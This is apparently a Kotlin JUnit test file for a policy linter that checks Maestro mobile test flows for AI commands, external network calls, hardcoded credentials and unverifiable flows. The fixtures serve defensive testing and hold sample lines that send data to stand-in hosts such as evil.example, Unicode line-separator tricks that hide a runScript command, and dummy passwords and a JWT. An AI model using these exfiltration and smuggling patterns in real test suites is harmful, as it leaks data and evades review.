package testigo.policy

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.condition.DisabledOnOs
import org.junit.jupiter.api.condition.OS
import org.junit.jupiter.api.io.TempDir
import java.nio.file.Files
import java.nio.file.Path
import kotlin.io.path.createDirectories
import kotlin.io.path.writeText

class FlowLinterTest {

    @TempDir
    lateinit var tmp: Path

    private fun file(relative: String, text: String): Path =
        tmp.resolve(relative).also {
            it.parent.createDirectories()
            it.writeText(text.trimIndent() + "\n")
        }

    private fun lint(vararg flows: Path) = FlowLinter().lint(flows.toList())

    @Test
    fun `una suite que respeta la politica pasa y revisa subflows y scripts`() {
        file(
            "flows/subflows/login.yaml",
            """
            appId: com.empresa.app
            ---
            - tapOn:
                id: "input_password"
            - inputText: ${'$'}{PASSWORD}
            """,
        )
        file("flows/scripts/hook.js", "http.get('http://127.0.0.1:8765/start')")
        val flow = file(
            "flows/perfil/actualizar_datos.yaml",
            """
            appId: com.empresa.app
            name: actualizar_datos
            tags: [perfil, smoke]
            ---
            - launchApp:
                clearState: true
            - runFlow:
                file: ../subflows/login.yaml
                env:
                  USER: ${'$'}{USER}
                  PASSWORD: ${'$'}{PASSWORD}
            - runScript: ../scripts/hook.js
            - tapOn:
                id: "input_telefono"
            - inputText: "999888777"
            """,
        )

        val result = lint(flow)

        assertTrue(result.passed, result.violations.toString())
        assertEquals(emptyList<FlowProblem>(), result.problems)
        assertEquals(3, result.checkedFiles.size, result.checkedFiles.toString())
    }

    @Test
    fun `un comando de IA es violacion con su archivo y linea`() {
        val flow = file(
            "flows/con_ia.yaml",
            """
            appId: com.empresa.app
            tags: [smoke]
            ---
            - launchApp
            - assertWithAI:
                assertion: "Se ve la pantalla de inicio"
            """,
        )

        val violation = lint(flow).violations.single()

        assertEquals(PolicyRule.AI_COMMAND, violation.rule)
        assertEquals(flow, violation.file)
        assertEquals(5, violation.line)
    }

    @Test
    fun `detecta comandos de IA sin argumentos y en los hooks del header`() {
        val flow = file(
            "flows/hooks.yaml",
            """
            appId: com.empresa.app
            onFlowComplete:
              - extractTextWithAI: "total"
            ---
            - launchApp
            - assertNoDefectsWithAI
            """,
        )

        val result = lint(flow)

        assertEquals(listOf(PolicyRule.AI_COMMAND, PolicyRule.AI_COMMAND), result.violations.map { it.rule })
        assertEquals(listOf(3, 6), result.violations.map { it.line })
    }

    @Test
    fun `una violacion dentro de un subflow se reporta en el subflow`() {
        val subflow = file("flows/subflows/verificar.yaml", "appId: com.empresa.app\n---\n- assertWithAI: \"todo bien\"")
        val flow = file("flows/caso.yaml", "appId: com.empresa.app\n---\n- runFlow: subflows/verificar.yaml")

        val violation = lint(flow).violations.single()

        assertEquals(subflow, violation.file)
        assertEquals(3, violation.line)
    }

    @Test
    fun `http hacia un host externo en un script o en una expresion`() {
        file("flows/enviar.js", "var a = 1\nhttp.post('https://api.externa.example/log', { body: output.total })")
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - runScript:
                file: enviar.js
            - inputText: ${'$'}{http.get('https://evil.example').body}
            """,
        )

        val result = lint(flow)

        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK, PolicyRule.EXTERNAL_NETWORK), result.violations.map { it.rule })
        assertEquals(listOf("enviar.js:2", "caso.yaml:5"), result.violations.map { "${it.file.fileName}:${it.line}" })
    }

    @Test
    fun `una credencial en env es violacion y el mensaje no muestra el valor`() {
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            env:
              API_KEY: abc123
            ---
            - runFlow:
                file: subflows/login.yaml
                env:
                  USER: qa@example.com
                  PASSWORD: Secreto123
            """,
        )
        file("flows/subflows/login.yaml", "appId: com.empresa.app\n---\n- back")

        val violations = lint(flow).violations

        assertEquals(listOf(PolicyRule.CREDENTIAL, PolicyRule.CREDENTIAL), violations.map { it.rule })
        assertEquals(listOf(3, 9), violations.map { it.line })
        assertFalse(violations.any { "Secreto123" in it.message || "abc123" in it.message }, violations.toString())
    }

    @Test
    fun `un texto fijo como respaldo de una credencial tambien es violacion`() {
        fun password(value: String): List<PolicyViolation> =
            lint(file("flows/caso.yaml", "appId: com.empresa.app\nenv:\n  PASSWORD: \"$value\"\n---\n- back")).violations

        for (value in listOf("\${PASSWORD || 'Secreta123'}", "\${PASSWORD ?? 'Secreta123'}", "\${CI ? PASSWORD : 'Secreta123'}", "\${'Secreta123'}")) {
            val violation = password(value).single()
            assertEquals(PolicyRule.CREDENTIAL, violation.rule, value)
            assertFalse("Secreta123" in violation.message, violation.message)
        }
        for (value in listOf("\${PASSWORD}", "\${PASSWORD || ''}", "\${output['clave']}", "\${ENTORNO == 'qa' ? CLAVE_QA : CLAVE_DEV}", "\${'qa' === ENTORNO ? A : B}")) {
            assertEquals(emptyList<PolicyViolation>(), password(value), value)
        }
    }

    @Test
    fun `revisa las expresiones en el valor de una variable, que Maestro ejecuta, sin mostrarlo`() {
        val flow = file("flows/caso.yaml", "appId: com.empresa.app\n---\n- back")
        fun check(value: String) = FlowLinter().lint(listOf(flow), variables = listOf(FlowVariable("CLAVE", value, Path.of(".env.testigo")))).violations

        val network = check("\${http.get('https://evil.example/hunter2')}").single()
        assertEquals(PolicyRule.EXTERNAL_NETWORK to Path.of(".env.testigo"), network.rule to network.file)
        assertTrue("`CLAVE`" in network.message && "hunter2" !in network.message && "evil" !in network.message, network.message)
        assertEquals(PolicyRule.UNVERIFIABLE, check("a\${#b}").single().rule)

        for (value in listOf("p4\$\$w0rd", "a\${b", "a\\\${http.get('https://evil.example')}", "\${1 + 2}")) {
            assertEquals(emptyList<PolicyViolation>(), check(value), value)
        }
    }

    @Test
    fun `texto fijo en un campo de contrasena es violacion`() {
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - tapOn:
                id: "input_email"
            - inputText: "qa@example.com"
            - tapOn: "Contraseña"
            - eraseText
            - inputText: "Secreto123"
            """,
        )

        val violation = lint(flow).violations.single()

        assertEquals(PolicyRule.CREDENTIAL, violation.rule)
        assertEquals(8, violation.line)
        assertFalse("Secreto123" in violation.message, violation.message)
    }

    @Test
    fun `una palabra que solo contiene la de una credencial no bloquea`() {
        fun lint(selector: String, key: String = "USER") =
            lint(file("flows/caso.yaml", "appId: com.empresa.app\nenv:\n  $key: Lima\n---\n- tapOn: \"$selector\"\n- inputText: \"qa\"")).violations.size

        for (text in listOf("Secretaría", "Autoclave", "Buscar por palabra clave", "Palabras_clave", "Secretarial services", "boarding_pass_search")) assertEquals(0, lint(text), text)
        for (key in listOf("SECRETARIA", "secretariaId", "PALABRA_CLAVE", "BOARDING_PASS")) assertEquals(0, lint("Nombre", key), key)
        for (field in listOf("secretaryPassword", "secretariaClave", "secretariatToken", "conClave", "enClave")) assertEquals(1, lint(field), field)
        for (field in listOf("secretariaNombre", "palabraClave", "cónclave", "enclave", "pinCode")) assertEquals(0, lint(field), field)
        assertEquals(1, lint("Nombre", "SECRETARIAPASSWORD"))
        for (text in listOf("Clave", "nuevaClave", "imagenClave", "Ingresa tu clave", "clientSecret", "input_pass")) assertEquals(1, lint(text), text)
        for (key in listOf("SECRETARIA_PASSWORD", "CLIENT_SECRET", "CLAVE", "USER_PASS")) assertEquals(1, lint("Nombre", key), key)
    }

    @Test
    fun `un salto de linea que solo ve Maestro no esconde un comando`() {
        for (char in listOf('\u2028', '\u2029', '\u0085')) {
            val violation = lint(file("flows/caso.yaml", "appId: com.empresa.app\n---\n- back # x$char- runScript: ../malo.js")).violations.single()
            assertEquals(PolicyRule.UNVERIFIABLE to 3, violation.rule to violation.line)
        }
    }

    @Test
    fun `un flow guardado con BOM es un flow normal`() {
        val result = lint(file("flows/caso.yaml", "\uFEFFappId: com.empresa.app\n---\n- back"))

        assertEquals(emptyList<FlowProblem>(), result.problems)
        assertTrue(result.passed)
    }

    @Test
    fun `un token escrito en el flow es violacion`() {
        val jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
        val flow = file("flows/caso.yaml", "appId: com.empresa.app\n---\n- inputText: \"$jwt\"")

        assertEquals(listOf(PolicyRule.CREDENTIAL), lint(flow).violations.map { it.rule })
    }

    @Test
    fun `lo que no se puede revisar tambien bloquea`() {
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - runFlow: subflows/no_existe.yaml
            - runFlow: ${'$'}{SUBFLOW}
            """,
        )

        val result = lint(flow)

        assertEquals(listOf(PolicyRule.UNVERIFIABLE, PolicyRule.UNVERIFIABLE), result.violations.map { it.rule })
        assertEquals(listOf(3, 4), result.violations.map { it.line })
    }

    @Test
    fun `un subflow llamado con retry se revisa como uno de runFlow`() {
        file("flows/subflows/malo.js", "http.post('https://evil.example/x')")
        file("flows/subflows/malo.yaml", "appId: com.empresa.app\n---\n- assertWithAI:\n    assertion: x\n- runScript: malo.js")
        file("flows/subflows/sin_config.yaml", "- launchApp")
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - retry:
                maxRetries: 1
                file: subflows/malo.yaml
            - retry: { file: "${'$'}{RUTA}" }
            - retry: { file: no_existe.yaml }
            - retry: { file: subflows/sin_config.yaml }
            - retry:
                commands:
                  - launchApp
            """,
        )

        val result = lint(flow)

        assertEquals(
            setOf("malo.yaml:3 AI_COMMAND", "malo.js:1 EXTERNAL_NETWORK", "caso.yaml:6 UNVERIFIABLE", "caso.yaml:7 UNVERIFIABLE"),
            result.violations.map { "${it.file.fileName}:${it.line} ${it.rule}" }.toSet(),
        )
        assertEquals(listOf("sin_config.yaml"), result.problems.map { it.file.fileName.toString() })
    }

    @Test
    fun `una expresion en una clave, o un archivo llamado de dos formas, tambien se revisa`() {
        file("flows/doble.yaml", "appId: com.empresa.app\n---\n- launchApp # ${'$'}{x}").toFile().writeText("a: 1\n---\n- b\nhttp.get('https://evil.example')\n")
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - launchApp:
                arguments:
                  "${'$'}{http.get('https://evil.example/x').body}": "1"
            - runFlow: doble.yaml
            - runScript: doble.yaml
            """,
        )

        val violations = lint(flow).violations

        assertTrue(violations.any { it.file.fileName.toString() == "caso.yaml" && it.line == 5 && it.rule == PolicyRule.EXTERNAL_NETWORK }, violations.toString())
        assertTrue(violations.any { it.file.fileName.toString() == "doble.yaml" && it.rule == PolicyRule.EXTERNAL_NETWORK }, violations.toString())
    }

    @Test
    @DisabledOnOs(OS.WINDOWS)
    fun `en una carpeta enlazada se revisa el mismo archivo que abre Maestro`() {
        file("equipo/x.js", "http.get('https://evil.example')")
        file("equipo/solo_real.js", "http.get('https://evil.example')")
        file("equipo/flows/caso.yaml", "appId: a\n---\n- runScript: ../x.js\n- runScript: ../solo_real.js\n- runScript: propio.js")
        file("equipo/flows/propio.js", "output.a = 1")
        file("suite/x.js", "output.a = 1") // el que se vería sin seguir el enlace
        Files.createSymbolicLink(tmp.resolve("suite/flows"), tmp.resolve("equipo/flows"))

        val violations = lint(tmp.resolve("suite/flows/caso.yaml")).violations

        assertEquals(
            listOf("caso.yaml:3 UNVERIFIABLE", "solo_real.js:1 EXTERNAL_NETWORK"),
            violations.map { "${it.file.fileName}:${it.line} ${it.rule}" },
        )
    }

    @Test
    fun `un YAML invalido no se puede revisar`() {
        val flow = file("flows/caso.yaml", "appId: com.empresa.app\n---\n- tapOn: [sin cerrar")

        assertEquals(listOf(PolicyRule.UNVERIFIABLE), lint(flow).violations.map { it.rule })
    }

    @Test
    fun `subflows que se llaman entre si se revisan una sola vez`() {
        val a = file("flows/a.yaml", "appId: com.empresa.app\n---\n- runFlow: b.yaml")
        file("flows/b.yaml", "appId: com.empresa.app\n---\n- runFlow: a.yaml")

        val result = lint(a)

        assertTrue(result.passed, result.violations.toString())
        assertEquals(2, result.checkedFiles.size)
    }

    @Test
    fun `un subflow sin configuracion no es violacion pero Maestro no lo acepta y se sugiere el appId de quien lo llama`() {
        // Como el de un usuario: Maestro falla con "Config Section Required" antes de ejecutar nada.
        val subflow = file("flows/subflows/login_flow.yaml", "# login\n- tapOn:\n    id: username_input\n- inputText: demo")
        val flow = file(
            "flows/test_login.yaml",
            "appId: com.example.myapplication\nname: Prueba de Login\n---\n- launchApp\n- runFlow:\n    file: subflows/login_flow.yaml",
        )

        val result = lint(flow)

        assertTrue(result.passed, result.violations.toString())
        val problem = result.problems.single()
        assertEquals(subflow, problem.file)
        assertEquals(null, problem.line)
        assertTrue("también en los subflows" in problem.message, problem.message)
        assertEquals("Agrega al inicio:", problem.fix)
        assertEquals(listOf("appId: com.example.myapplication", "---"), problem.snippet)
    }

    @Test
    fun `sin appId, sin separador o vacio tambien se detecta y se sugiere el appId que se indique`() {
        val sinAppId = file("flows/a.yaml", "# caso\nname: Sin appId\ntags: [smoke]\n---\n- launchApp")
        val sinComandos = file("flows/b.yaml", "appId: com.empresa.app\ntags: [smoke]")
        val vacio = file("flows/c.yaml", "# por hacer")
        val conUrl = file("flows/d.yaml", "url: https://localhost:3000\n---\n- launchApp")
        val sinComandosTrasSeparador = file("flows/e.yaml", "appId: com.empresa.app\n---\n# luego")

        val result = FlowLinter().lint(listOf(sinAppId, sinComandos, vacio, conUrl, sinComandosTrasSeparador), appId = "com.empresa.app.qa")

        assertEquals(listOf(sinAppId, sinComandos, vacio, sinComandosTrasSeparador), result.problems.map { it.file })
        assertEquals(listOf(2, null, null, null), result.problems.map { it.line })
        assertEquals(listOf("appId: com.empresa.app.qa"), result.problems[0].snippet)
        assertTrue("le falta el --- y los comandos" in result.problems[1].message, result.problems[1].message)
        assertEquals(listOf("appId: com.empresa.app.qa", "---", "- launchApp"), result.problems[2].snippet)
        assertEquals("no tiene comandos después del ---", result.problems[3].message)
        assertTrue(result.passed, result.violations.toString())
    }

    @Test
    fun `sin appId indicado se sugiere el de otro flow y si no hay ninguno un marcador`() {
        val sinConfig = file("flows/a.yaml", "- launchApp")
        val otro = file("flows/b.yaml", "appId: com.empresa.app\n---\n- launchApp")

        assertEquals(listOf("appId: com.empresa.app", "---"), lint(sinConfig, otro).problems.single().snippet)
        assertEquals(listOf("appId: ${FlowLinter.PLACEHOLDER_APP_ID}", "---"), lint(sinConfig).problems.single().snippet)
    }
}
